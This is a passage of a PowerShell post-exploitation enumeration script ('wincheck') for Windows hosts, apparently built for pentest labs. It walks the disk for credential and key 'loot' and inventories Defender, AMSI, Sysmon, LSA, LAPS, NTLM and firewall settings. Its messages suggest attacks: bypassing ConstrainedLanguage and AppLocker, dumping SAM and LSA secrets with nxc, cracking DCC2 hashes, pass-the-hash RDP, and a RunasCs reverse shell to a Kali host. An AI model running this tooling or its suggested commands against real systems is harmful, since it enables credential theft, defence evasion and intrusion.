    'rempl', 'UNP', 'Embedded Lockdown Manager', 'dotnet', 'Hyper-V', 'PackageManagement', 'Microsoft OneDrive',
    'Common Files\microsoft shared', 'Common Files\System', 'Common Files\Services', 'Common Files\SpeechEngines',
    'Microsoft\Edge', 'Microsoft\EdgeUpdate', 'Microsoft\EdgeCore', 'Microsoft\EdgeWebView', 'Microsoft\Temp') { $Skip += "$p\$n" }
}
foreach ($n in 'Microsoft', 'Microsoft OneDrive', 'Package Cache', 'Packages', 'regid.1991-06.com.microsoft', 'SoftwareDistribution',
  'USOPrivate', 'USOShared', 'WindowsHolographicDevices', 'Comms', 'ntuser.pol', 'Application Data', 'Desktop', 'Documents',
  'Start Menu', 'Templates', 'Favorites', 'Microsoft Help', 'Whesvc') { $Skip += "ProgramData\$n" }
foreach ($n in 'Application Data', 'Cookies', 'Local Settings', 'My Documents', 'NetHood', 'PrintHood', 'Recent', 'SendTo', 'Start Menu',
  'Templates', 'NTUSER.DAT*', 'ntuser.ini', 'ntuser.pol', 'IntelGraphicsProfiles', 'MicrosoftEdgeBackups',
  'Documents\My Music', 'Documents\My Pictures', 'Documents\My Videos', 'Favorites\Links', 'Favorites\Bing.url',
  'Favorites\Microsoft Websites', 'Favorites\MSN Websites', 'Favorites\Windows Live', 'Favorites\Links for United States',
  'Links\*.lnk', 'Searches\*.search-ms', 'Searches\*.searchconnector-ms', 'Pictures\Camera Roll', 'Pictures\Saved Pictures',
  'Videos\Captures', 'Desktop\Microsoft Edge.lnk', 'AppData\Roaming\Microsoft', 'AppData\Roaming\Adobe', 'AppData\LocalLow\Microsoft',
  'AppData\Local\Microsoft', 'AppData\Local\Packages', 'AppData\Local\Temp', 'AppData\Local\ConnectedDevicesPlatform',
  'AppData\Local\D3DSCache', 'AppData\Local\PlaceholderTileLogoFolder', 'AppData\Local\Publishers', 'AppData\Local\PeerDistRepub',
  'AppData\Local\Comms', 'AppData\Local\CrashDumps', 'AppData\Local\IconCache.db', 'AppData\Local\Application Data',
  'AppData\Local\History', 'AppData\Local\Temporary Internet Files', 'AppData\Local\Diagnostics', 'AppData\Local\ElevatedDiagnostics',
  'AppData\Local\MicrosoftEdge', 'AppData\Local\GDIPFONTCACHEV1.DAT') { $Skip += "Users\*\$n" }
# lab plumbing, not part of Windows
if ($true) {
  $Skip += 'Program Files\VMware', 'Program Files\Common Files\VMware', 'Program Files (x86)\VMware', 'ProgramData\VMware',
    'Program Files\Amazon', 'Program Files (x86)\Amazon', 'ProgramData\Amazon', 'Users\*\AppData\Roaming\VMware', 'Users\*\AppData\Local\VMware'
}

function ToRx($list) {
  $p = @(); foreach ($i in $list) { $p += ([regex]::Escape($i) -replace '\\\*', '[^\\]*') }
  [regex]('(?i)^(?:' + ($p -join '|') + ')$')
}
$SkipRx = ToRx $Skip
$OpenRx = ToRx $Open
# files worth a look inside an unusual folder: config, script, backup, key, database, document, installer
$HotRx = [regex]('(?i)\.(txt|ini|inf|conf|config|cfg|cnf|xml|json|ya?ml|env|properties|log|bak|old|orig|sav|sql|db|sqlite3?|mdb|accdb|kdbx?|ps1|psm1|bat|cmd|vbs|sh|py|zip|7z|rar|tar|gz|tgz|pfx|p12|pem|key|ppk|rdp|ovpn|csv|xlsx?|docx?|pdf|exe|msi|jar|war|dmp|vhdx?|vmdk)$|^(id_(rsa|dsa|ecdsa|ed25519)|authorized_keys|\.htpasswd|\.git-credentials|\.env)$|pass|cred|secret|config|setting|connect|database|backup')

# One walk of the drive. It prints what is outside the baseline and keeps every such file path in $script:UFiles:
# the loot list, the password search and the watch all work on that list, so the disk is read once.
$script:UFiles = @()
$script:UDirs = @()
$script:ODirs = @()
$script:UCut = 0
function Line($f) { '{0:yyyy-MM-dd}  {1,13:N0}  {2}' -f $f.LastWriteTime, $f.Length, $f.FullName }
# library and cache folders are dropped by findstr before PowerShell sees a line: they are the bulk of a disk and hold no loot
$NPRUNE = '\node_modules\', '\site-packages\', '\dist-packages\', '\.git\objects\', '\__pycache__\', '\.cargo\', '\.rustup\', '\.npm\', '\.nuget\', '\.gradle\', '\.m2\', '\.conda\', '\.pyenv\', '\.nvm\', '\WinSxS\', '\Cache\', '\Code Cache\', '\GPUCache\', '\CachedData\', '\Lib\test\'
$NPARG = ($NPRUNE | ForEach-Object { "/c:`"$_\`"" }) -join ' '
$DCAP = 60000; $TCAP = 300000
function DirFiles($d) {
  $room = $TCAP - $script:UFiles.Count; if ($room -gt $DCAP) { $room = $DCAP }
  if ($room -le 0) { $script:UCut++; return @() }
  $r = @(& cmd.exe /c "dir /s /b /a:-d `"$d`" 2>nul | findstr /v /i /l $NPARG" | Select-Object -First ($room + 1))
  if ($r.Count -gt $room) { $script:UCut++; $r = $r[0..($room - 1)] }
  $r
}
# the hot list of a folder: by file name, on the full path (one regex pass, no pipeline)
$HotPathRx = '(?i)\.(txt|ini|inf|conf|config|cfg|cnf|xml|json|ya?ml|env|properties|log|bak|old|orig|sav|sql|db|sqlite3?|mdb|accdb|kdbx?|ps1|psm1|bat|cmd|vbs|sh|py|zip|7z|rar|tar|gz|tgz|pfx|p12|pem|key|ppk|rdp|ovpn|csv|xlsx?|docx?|pdf|exe|msi|jar|war|dmp|vhdx?|vmdk)$|\\(id_(rsa|dsa|ecdsa|ed25519)|authorized_keys|\.htpasswd|\.git-credentials|\.env)$|(pass|cred|secret|config|setting|connect|database|backup)[^\\]*$'
function ShowDir($d) {
  $ev = $null; $top = @(Get-ChildItem -LiteralPath $d.FullName -Force -ErrorVariable ev -ErrorAction SilentlyContinue)
  if ($top.Count -eq 0 -and $ev) { "[NOACCESS] $($d.FullName)"; return }
  $before = $script:UCut
  $all = @(DirFiles $d.FullName)
  $script:UDirs += $d.FullName
  if ($all.Count) { $script:UFiles += $all }
  $hot = @(); if ($all.Count) { $hot = @(@($all -match $HotPathRx) -notmatch $PRUNE) }
  if ($hot.Count -gt 3000) { $hot = $hot[0..2999] }
  $hot = @($hot | Sort-Object { $_.Split('\').Count } | Select-Object -First ($Max * 3))
  $hf = @($hot | ForEach-Object { Get-Item -LiteralPath $_ -Force -ErrorAction SilentlyContinue } | Sort-Object LastWriteTime -Descending)
  '[DIR ] {0}   (modified {1:yyyy-MM-dd}, files {2}{3})' -f $d.FullName, $d.LastWriteTime, $all.Count, $(if ($script:UCut -gt $before) { ' or more: the list was cut' } else { '' })
  $n = 0
  foreach ($f in $hf) { if ($Max -gt 0 -and $n -ge $Max) { "         ... more files: dir /a /s /b `"$($d.FullName)`""; break }; '    ' + (Line $f); $n++ }
}
function Walk($dir) {
  $ev = $null
  $items = @(Get-ChildItem -LiteralPath $dir -Force -ErrorVariable ev -ErrorAction SilentlyContinue)
  if ($items.Count -eq 0 -and $ev) { "[NOACCESS] $dir"; return }
  $script:ODirs += $dir
  foreach ($i in $items) {
    $rel = $i.FullName.Substring($Root.Length)
    if ($i.Name -eq 'desktop.ini' -or $i.Name -eq 'Thumbs.db' -or $SkipRx.IsMatch($rel)) { continue }
    if (-not $i.PSIsContainer) { $script:UFiles += $i.FullName; '[FILE] ' + (Line $i); continue }
    if ("$($i.Attributes)" -match 'ReparsePoint') { "[LINK] $($i.FullName)"; continue }
    if ($OpenRx.IsMatch($rel)) { Walk $i.FullName } else { ShowDir $i }
  }
}
# folders that hold other people's code and caches: counted in the walk, not searched for loot
$PRUNE = '(?i)\\(node_modules|site-packages|dist-packages|\.git|\.svn|__pycache__|\.cache|\.cargo|\.rustup|\.npm|\.nuget|\.vscode[^\\]*|\.gradle|\.m2|\.conda|\.pyenv|\.nvm|WinSxS|Lib\\test|Cache|Code Cache|GPUCache|CachedData|logs?)\\'

function Main {
"wincheck  $(Get-Date -Format 'yyyy-MM-dd HH:mm')  user $MyName  host $env:COMPUTERNAME"
PeasStart

Sec '0. Host'
$cv = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
$script:Build = 0; if ("$($cv.CurrentBuild)" -match '^\d+$') { $script:Build = [int]$cv.CurrentBuild }
$script:IsServer = ("$($cv.InstallationType)" -match 'Server') -or ("$($cv.ProductName)" -match 'Server')
$arch = if ($env:PROCESSOR_ARCHITEW6432) { $env:PROCESSOR_ARCHITEW6432 } else { $env:PROCESSOR_ARCHITECTURE }
Inf "$($cv.ProductName) $($cv.DisplayVersion)$($cv.CSDVersion), build $($cv.CurrentBuild).$($cv.UBR), $arch"
if ($script:TempWas) { Inf "TEMP of this shell ($script:TempWas) is missing or closed to this account: for this run TEMP is the report folder (Add-Type and winPEAS need a temp folder)" }
if ($env:PROCESSOR_ARCHITEW6432) { Mid "this PowerShell is 32-bit on a 64-bit Windows: start $WIN\sysnative\WindowsPowerShell\v1.0\powershell.exe for 64-bit tools" }
# the kind of logon. A network logon (WinRM, evil-winrm) holds NETWORK and none of INTERACTIVE, REMOTE INTERACTIVE, BATCH or SERVICE.
# Windows refuses it WMI, the service manager list and the owners of processes: the registry and .NET take their place below
$script:NetLogon = (@($script:Sids) -contains 'S-1-5-2') -and -not @($script:Sids | Where-Object { $_ -match '^S-1-5-(3|4|6|14)$' }).Count
$script:Sess = (Get-Process -Id $PID).SessionId
if ($script:NetLogon -and -not $AdminFull) { Mid 'this is a network logon (WinRM): Windows refuses it WMI, the list of services and the owners of processes. wincheck reads the registry instead, and names below what it still could not read. Every check in one run: an interactive logon, RunasCs.exe <user> <pass> powershell.exe -r <kali>:<port> -l 2 (a shell started from this one is a network logon too)' }
$cs = Wmi Win32_ComputerSystem
$script:Domain = ''; $script:IsDC = $false
if ($cs) {
  if ($cs.PartOfDomain) { $script:Domain = "$($cs.Domain)" }
  $script:IsDC = ($cs.DomainRole -ge 4)
  Inf ("domain: " + $(if ($cs.PartOfDomain) { "$($cs.Domain)$(if ($script:IsDC) { ' (this host is a domain controller)' })" } else { "none (workgroup $($cs.Domain))" }) + ", logon server $env:LOGONSERVER")
} else {
  # the primary DNS suffix is the domain of a joined host; LanmanNT is the product type of a domain controller
  $script:Domain = "$(Reg 'HKLM:\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters' 'Domain')"
  $script:IsDC = ("$(Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\ProductOptions' 'ProductType')" -eq 'LanmanNT')
  Inf ("domain: " + $(if ($script:Domain) { "$script:Domain$(if ($script:IsDC) { ' (this host is a domain controller)' })" } else { 'none' }) + ", logon server $env:LOGONSERVER  (from the registry: WMI is closed)")
}
Inf "shell: integrity $IL, PowerShell $($PSVersionTable.PSVersion), language mode $($ExecutionContext.SessionState.LanguageMode)"
# the PowerShell 2 engine: its own .NET 2 runtime and its own copy of System.Management.Automation. Server 2025 and Windows 11 24H2 ship
# without it, Server 2016 to 2022 only with the feature and .NET 3.5: "powershell -version 2" is named only where it can start
$script:PS2Eng = ((Test-Path "$WIN\Microsoft.NET\Framework64\v2.0.50727\mscorlib.dll") -or (Test-Path "$WIN\Microsoft.NET\Framework\v2.0.50727\mscorlib.dll")) -and (Test-Path "$WIN\assembly\GAC_MSIL\System.Management.Automation\1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll")
Det "PowerShell 2 engine: $(if ($script:PS2Eng) { 'installed, powershell -version 2 starts it (no AMSI, no script block log, no ConstrainedLanguage there)' } else { 'not on this host: powershell -version 2 does not start' })"
if (-not $Full) {
  Mid "ConstrainedLanguage mode, this run is reduced. Not done here: Defender status, LDAP queries (section 13), leaked handles, the query of a local SQL Server, the Credential Locker and the clipboard, the pipe list, process owners in the watch, the ACL of a registry key with * in its name (HKLM\SOFTWARE\Classes\*); a SecureString file and every saved password (Credential Manager, browser, VNC, WinSCP, mRemoteNG, RDCMan) is named, not opened. For the full run: $(if ($script:PS2Eng) { 'powershell -version 2 -ep bypass -File <this file> (the PowerShell 2 engine is installed), or ' } else { 'the PowerShell 2 engine is not on this host, powershell -version 2 does not help. ' })$(if ($script:PS2Eng) { 'start' } else { 'Start' }) the script from a folder the policy allows ($WIN\System32\spool\drivers\color, $WIN\Tasks), or through InstallUtil"
}
$net = @(); foreach ($v in 'v2.0.50727', 'v3.0', 'v3.5') { if ((Reg "HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\$v" 'Install') -eq 1) { $net += $v } }
$r4 = Reg 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full' 'Release'; if ($r4) { $net += "v4 (release $r4)" }
$script:Net4 = [bool]$r4; $script:Net35 = ($net -contains 'v3.5')
Det ".NET: $($net -join ', ')"
$tools = @(); foreach ($t in 'python', 'python3', 'py', 'perl', 'ruby', 'php', 'node', 'java', 'git', 'ssh', 'scp', 'curl', 'wget', 'nc', 'ncat', 'tar', 'wsl', 'bash', 'docker', 'gcc', 'csc', 'certutil', 'bitsadmin') { if (Get-Command $t -ErrorAction SilentlyContinue) { $tools += $t } }
Det "tools: $($tools -join ' ')"
# wsl.exe ships with Windows (Server 2025 too) without a Linux in it: only an installed distribution counts
if ($tools -contains 'wsl' -or $tools -contains 'bash') {
  $dist = @(Get-ChildItem 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Lxss' -ErrorAction SilentlyContinue | ForEach-Object { (Get-ItemProperty -LiteralPath $_.PSPath).DistributionName } | Where-Object { $_ })
  if ($dist.Count) { Mid "WSL with a Linux installed for you ($($dist -join ', ')): wsl whoami (root inside WSL reads the Windows disk under /mnt/c with your rights; look for its bash history)" }
  else { Det 'wsl.exe or bash.exe is here, but no Linux distribution is installed for this account: not a route' }
}

# protection
$mp = $null; if (Get-Command Get-MpComputerStatus -ErrorAction SilentlyContinue) { $mp = Get-MpComputerStatus }
if ($mp) { Inf "Defender: real-time $($mp.RealTimeProtectionEnabled), tamper protection $($mp.IsTamperProtected), signatures $($mp.AntivirusSignatureLastUpdated)" }
else { $wd = Get-Service WinDefend; if ($wd) { Inf "Defender service: $($wd.Status)" } }
if ($script:WmiOk -ne $false) { foreach ($av in @(Get-WmiObject -Namespace root\SecurityCenter2 -Class AntiVirusProduct)) { if ($av.displayName -notmatch 'Defender') { Inf "antivirus: $($av.displayName)" } } }
$ex = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths'
if ($ex) { $ex.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { Mid "Defender excluded folder: $($_.Name)" } }
# Sysmon logs every process with its command line; an AMSI provider of another product scans scripts next to Defender
foreach ($sn in 'Sysmon', 'Sysmon64') { $sv = Get-ItemProperty -LiteralPath "HKLM:\SYSTEM\CurrentControlSet\Services\$sn" -ErrorAction SilentlyContinue; if ($sv) { Inf "Sysmon is installed ($($sv.ImagePath)): it logs every process with its command line, yours too. An admin reads what others ran: wevtutil qe Microsoft-Windows-Sysmon/Operational /c:200 /rd:true /f:text" } }
$amsi = @(Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\AMSI\Providers' -ErrorAction SilentlyContinue | ForEach-Object { $ai0 = $_.PSChildName; "$ai0 $((Get-ItemProperty -LiteralPath "HKLM:\SOFTWARE\Classes\CLSID\$ai0\InprocServer32" -ErrorAction SilentlyContinue).'(default)')" })
if ($amsi.Count) { Det "AMSI providers: $($amsi -join '; ')" }
if (@(Get-ChildItem 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\SrpV2' -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.PSChildName -match '^\{' }).Count -gt 0) {
  Mid "AppLocker rules exist: run tools from $WIN\System32\spool\drivers\color or $WIN\Tasks (Get-AppLockerPolicy -Effective -Xml shows the rules)"
}
$lsa = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
# LSA protection (RunAsPPL, RunAsPPLBoot on Windows 11 22H2 and Server 2025) and Credential Guard (the process LsaIso.exe runs when it is on,
# with or without the registry value: Server 2025 and Windows 11 22H2 switch it on by themselves on a joined host that can run it)
function NSet($v) { if ("$v" -eq '') { 'not set' } else { "$v" } }
$ppl = Reg $lsa 'RunAsPPL'; $pplb = Reg $lsa 'RunAsPPLBoot'; $cgrun = [bool](Get-Process -Name LsaIso -ErrorAction SilentlyContinue)
Det "LSA: RunAsPPL $(NSet $ppl), RunAsPPLBoot $(NSet $pplb), Credential Guard LsaCfgFlags $(NSet (Reg $lsa 'LsaCfgFlags')) (policy $(NSet (Reg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard' 'LsaCfgFlags'))), LsaIso.exe $(if ($cgrun) { 'runs' } else { 'does not run' }), WDigest $(NSet (Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential')), cached logons $(NSet (Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'CachedLogonsCount'))"
if ("$ppl" -match '^[12]$' -or "$pplb" -match '^[12]$') { Inf "LSA protection is on (RunAsPPL $(NSet $ppl), RunAsPPLBoot $(NSet $pplb)): LSASS refuses a plain memory dump, also from an admin. The hives SAM, SYSTEM and SECURITY still give the local hashes, the LSA secrets and the cached logons. From Kali with an admin: nxc smb <this host> -u <admin> -p <password> --sam --lsa" }
if ($cgrun) { Inf 'Credential Guard runs (LsaIso.exe): LSASS holds no NT hash and no TGT of a domain account. Local accounts (SAM), LSA secrets, cached logons (DCC2) and the passwords of service accounts are still there for an admin' }
# sudo for Windows (Windows 11 24H2): an admin behind UAC raises one command from the console with it. It asks the same UAC prompt
$sdo = Reg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Sudo' 'Enabled'
if ("$sdo" -match '^[123]$') { Inf "sudo for Windows is on (Enabled $sdo): sudo <command> raises one command through the UAC prompt, for an account in Administrators only" }
# a domain member keeps the last logons of domain users (default 10): an admin reads them from the LSA secrets as DCC2 hashes
$cl = Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'CachedLogonsCount'
$clt = if ("$cl") { "$cl" } else { '10, the default' }
if ($script:Domain -and -not $script:IsDC -and "$cl" -ne '0') { Inf "domain logons are cached on this host (CachedLogonsCount $clt): with admin or SYSTEM the LSA secrets give a DCC2 hash for each domain user who logged on here (from Kali: nxc smb <this host> -u <admin> -p <password> --lsa). A DCC2 hash cannot be passed, only cracked: hashcat -m 2100" }
if ((Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential') -eq 1) { Mid 'WDigest keeps cleartext passwords in LSASS: with admin, a dump shows them' }
# legacy LAPS (the AdmPwd client), or Windows LAPS (built in since the April 2023 update, Server 2019 and newer): BackupDirectory 1 = Entra ID, 2 = Active Directory
$lapsw = ''; foreach ($lk in 'HKLM:\SOFTWARE\Microsoft\Policies\LAPS', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\LAPS', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\LAPS\Config') { $lb = Reg $lk 'BackupDirectory'; if ("$lb" -match '^[12]$' -and -not $lapsw) { $lapsw = "$lb" } }
$lapsl = (Test-Path "$env:ProgramFiles\LAPS\CSE\AdmPwd.dll") -or (Reg 'HKLM:\SOFTWARE\Policies\Microsoft Services\AdmPwd' 'AdmPwdEnabled')
if ($lapsw -or $lapsl -or (Test-Path 'HKLM:\SOFTWARE\Microsoft\Policies\LAPS')) { Mid "LAPS manages the local admin password ($(if ($lapsw) { "Windows LAPS, kept in $(if ($lapsw -eq '1') { 'Entra ID' } else { 'Active Directory: msLAPS-Password, or msLAPS-EncryptedPassword that only an allowed account opens' })" } else { 'legacy LAPS: ms-Mcs-AdmPwd' })): a user who may read it gets it from LDAP (nxc ldap -M laps)" }
# NTLM switched off for logons to this host (2 = deny all), or for the whole domain on a domain controller: a hash or a password then needs Kerberos
$ntr = Reg "$lsa\MSV1_0" 'RestrictReceivingNTLMTraffic'; $ntd = Reg 'HKLM:\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters' 'RestrictNTLMInDomain'
Det "NTLM: RestrictReceivingNTLMTraffic $ntr, RestrictSendingNTLMTraffic $(Reg "$lsa\MSV1_0" 'RestrictSendingNTLMTraffic'), RestrictNTLMInDomain $ntd, LmCompatibilityLevel $(Reg $lsa 'LmCompatibilityLevel')"
if ($ntr -eq 2 -or ($script:IsDC -and "$ntd" -match '^[1-7]$')) { Mid "NTLM logons are refused $(if ($ntr -eq 2) { 'by this host (RestrictReceivingNTLMTraffic 2)' } else { "in this domain (RestrictNTLMInDomain $ntd)" }): a password or hash from Kali needs Kerberos here. Use the host name, not the IP, with the clock in sync: nxc smb <host name> -u <user> -p <pass> -k, impacket-getTGT then KRB5CCNAME, evil-winrm -r <realm>" }
# Restricted Admin mode: 0 = on, RDP takes an NT hash in place of the password
$dra = Reg $lsa 'DisableRestrictedAdmin'; $rdpoff = Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' 'fDenyTSConnections'
if ("$dra" -eq '0') { Inf "Restricted Admin mode is on (DisableRestrictedAdmin 0)$(if ("$rdpoff" -eq '1') { ', but RDP is switched off' }): RDP takes the NT hash of an admin account, xfreerdp3 /v:<this host> /u:<user> /pth:<NT hash>" }
else { Det "Restricted Admin mode is off (DisableRestrictedAdmin $(if ("$dra") { $dra } else { 'not set' })): RDP with an NT hash is refused until an admin sets the value to 0" }
$pl = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell'
$td = Reg "$pl\Transcription" 'OutputDirectory'
if ((Reg "$pl\Transcription" 'EnableTranscripting') -eq 1) { Mid "PowerShell transcription is on: read the transcripts in $(if ($td) { $td } else { 'each user Documents folder' })" }
if ((Reg "$pl\ScriptBlockLogging" 'EnableScriptBlockLogging') -eq 1) { Inf 'PowerShell script block logging is on (event log 4104 holds typed commands, readable with Event Log Readers or admin)' }
if ((Reg "$pl\ModuleLogging" 'EnableModuleLogging') -eq 1) { Inf "PowerShell module logging is on for $(@((Get-ItemProperty -LiteralPath "$pl\ModuleLogging\ModuleNames").PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { $_.Name }) -join ', ') (event 4103: commands with their parameters)" }

# network and drives. WMI first; .NET and the registry when WMI is closed (they give the same facts)
$nets = @{}
$nac = @(Wmi Win32_NetworkAdapterConfiguration | Where-Object { $_.IPEnabled })
if ($nac.Count) {
  foreach ($n in $nac) {
    foreach ($ip in @($n.IPAddress)) { if ($ip -match '^(\d+\.\d+\.\d+)\.\d+$') { $nets[$matches[1]] = 1 } }
    Inf "network: $(@($n.IPAddress) -join ', ')  gateway $(@($n.DefaultIPGateway) -join ', ')  dns $(@($n.DNSServerSearchOrder) -join ', ')"
  }
} else {
  foreach ($n in @([Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces() | Where-Object { "$($_.OperationalStatus)" -eq 'Up' -and "$($_.NetworkInterfaceType)" -ne 'Loopback' })) {
    $ipp = $n.GetIPProperties(); $ips = @($ipp.UnicastAddresses | ForEach-Object { "$($_.Address)" }); if (-not $ips.Count) { continue }
    foreach ($ip in $ips) { if ($ip -match '^(\d+\.\d+\.\d+)\.\d+$') { $nets[$matches[1]] = 1 } }
    Inf "network: $($ips -join ', ')  gateway $(@($ipp.GatewayAddresses | ForEach-Object { "$($_.Address)" }) -join ', ')  dns $(@($ipp.DnsAddresses | ForEach-Object { "$_" }) -join ', ')"
  }
}
if ($nets.Count -gt 1) { Mid "this host sits in $($nets.Count) networks ($(@($nets.Keys | Sort-Object) -join '.x, ').x): a pivot to the others" }
# routes through a gateway to a network that is not the default route: a network this host reaches that the scan may not have seen
$rt = @(); $rall = @()
foreach ($l in @(route.exe print -4 2>$null)) {
  if ("$l" -notmatch '^\s*(\d+\.\d+\.\d+\.\d+)\s+(\d+\.\d+\.\d+\.\d+)\s+(\S+)\s+(\d+\.\d+\.\d+\.\d+)?\s*(\d+)\s*$') { continue }
  $rd = $matches[1]; $rg = $matches[3]; $r = "$rd/$($matches[2]) via $rg"; $rall += $r
  if ($rg -match '^\d+\.\d+\.\d+\.\d+$' -and $rd -ne '0.0.0.0' -and $rd -notmatch '^(127|224|255)\.') { $rt += $r }
}
$rt = @($rt | Sort-Object -Unique)
if ($rt.Count) { Mid "routes to other networks through a gateway: $((Cap $rt 8) -join ', ')" }
if ($rall.Count) { Det "routes: $((@($rall | Sort-Object -Unique)) -join ', ')" }
$arp = @(arp.exe -a 2>$null | Where-Object { $_ -match '^\s+(\d+\.\d+\.\d+\.\d+)\s+([0-9a-f]{2}-){5}[0-9a-f]{2}\s' -and $_ -notmatch '^\s+(22[4-9]|23\d|255)\.|\.255\s' } | ForEach-Object { ($_.Trim() -split '\s+')[0] })
if ($arp.Count) { Det "ARP neighbours (hosts this one talked to): $($arp -join ', ')" }
# a proxy or an auto-config script names an inner web host and may be the only way out
foreach ($k in 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Internet Settings', 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\CurrentVersion\Internet Settings') {
  $px = Reg $k 'ProxyServer'; $pac = Reg $k 'AutoConfigURL'
  if ($px -and (Reg $k 'ProxyEnable') -eq 1) { Inf "proxy in ${k}: $px" } elseif ($px) { Det "proxy set but off in ${k}: $px" }
  if ($pac) { Inf "proxy auto-config script in ${k}: $pac" }
}
# the machine proxy of WinHTTP (netsh winhttp set proxy), used by services: a binary value, length of the proxy at byte 12, the text from byte 16
$wh = Reg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Internet Settings\Connections' 'WinHttpSettings'
if ($wh -is [byte[]] -and $wh.Length -gt 16) {
  # plain casts, so the line reads in ConstrainedLanguage too
  $pl = [int]$wh[12] + 256 * [int]$wh[13]
  if ($pl -gt 0 -and $pl -le $wh.Length - 16) { Inf "machine proxy (WinHTTP, used by services): $(-join ($wh[16..(15 + $pl)] | ForEach-Object { [char][int]$_ }))" }
}
# the firewall, from the registry (no netsh, the same in every display language). A rule whose name does not start with @ was added after setup
$fp = 'HKLM:\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy'
$fw = @(); foreach ($p in 'DomainProfile', 'StandardProfile', 'PublicProfile') { $on = Reg "$fp\$p" 'EnableFirewall'; $g = Reg "HKLM:\SOFTWARE\Policies\Microsoft\WindowsFirewall\$p" 'EnableFirewall'; if ($g -ne $null) { $on = $g }; $fw += "$($p -replace 'Profile$', '') $(if ($on -eq 0) { 'off' } else { 'on' })" }
Det "firewall: $($fw -join ', ')"
# Windows 11 and Server 2025 add rules of their own apps under a plain name (ms-resource:..., one copy per user profile): each rule is
# listed once, and the rules of those apps go to the lists file, so a rule that a person added is not pushed off the line
$fr = @(); $frs = @(); $frseen = @{}; $frk = Get-ItemProperty -LiteralPath "$fp\FirewallRules" -ErrorAction SilentlyContinue
if ($frk) {
  foreach ($vn in $frk.PSObject.Properties) {
    if ('PSPath', 'PSParentPath', 'PSChildName', 'PSDrive', 'PSProvider' -contains $vn.Name) { continue }
    $v = "$($vn.Value)"
    if ($v -notmatch '\|Action=Allow\|' -or $v -notmatch '\|Active=TRUE\|' -or $v -notmatch '\|Dir=In\|' -or $v -notmatch '\|Name=([^|]*)\|' -or $matches[1] -like '@*') { continue }
    $nm = $matches[1]; $lp = if ($v -match '\|LPort=([^|]+)\|') { "port $($matches[1])" } else { 'any port' }; $ap = if ($v -match '\|App=([^|]+)\|') { ", $($matches[1])" } else { '' }
    $fe = "$nm ($lp$ap)"; if ($frseen.ContainsKey($fe)) { continue }; $frseen[$fe] = 1
    if ($nm -like 'ms-resource:*' -or $ap -match '(?i)\\(SystemApps|WindowsApps|EdgeWebView|Microsoft\\Edge(Update|Core)?)\\') { $frs += $fe } else { $fr += $fe }
  }
}
if ($fr.Count) { Inf "inbound firewall rules added after setup: $((Cap $fr 10) -join '; ')" }
if ($frs.Count) { Det "inbound firewall rules of Windows apps and Edge ($($frs.Count)): $($frs -join '; ')" }
foreach ($k in 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit', 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager') {
  $p = Get-ItemProperty -LiteralPath $k; if ($p) { Det "$(($k -replace '^.*\\', '')): $(@($p.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ', ')  (audit and event forwarding: what defenders see)" }
}
$hosts = @(Get-Content "$WIN\System32\drivers\etc\hosts" | Where-Object { $_ -match '^\s*\d' -and $_ -notmatch '^\s*(127\.0\.0\.1|::1)\s+localhost\s*$' })
if ($hosts.Count) { Inf 'hosts file:'; Ind (Cap $hosts 10) }
$ld = @(Wmi Win32_LogicalDisk)
if (-not $ld.Count) {
  # DriveInfo: 3 fixed, 4 network, 2 removable. The target of a mapped drive is in HKCU\Network
  foreach ($i in @([IO.DriveInfo]::GetDrives())) {
    $t = @{ 'Fixed' = 3; 'Network' = 4; 'Removable' = 2 }["$($i.DriveType)"]; if (-not $t) { continue }
    $sz = 0; $vl = ''; try { if ($i.IsReady) { $sz = $i.TotalSize; $vl = $i.VolumeLabel } } catch { }
    $id = $i.Name.TrimEnd('\'); $pn = "$(Reg "HKCU:\Network\$($id.TrimEnd(':'))" 'RemotePath')"
    $ld += New-Object PSObject -Property @{ DeviceID = $id; DriveType = $t; ProviderName = $pn; VolumeName = $vl; Size = $sz }
  }
}
foreach ($d in $ld) {
  if ($d.DeviceID -eq $SD) { continue }
  if ($d.DriveType -eq 4) { Mid "mapped network drive $($d.DeviceID) -> $($d.ProviderName)" }
  elseif ($d.DriveType -eq 3 -or ($d.DriveType -eq 2 -and $d.Size)) {
    # every other fixed or plugged-in drive joins the file search by itself (the same limits as a folder of the system drive)
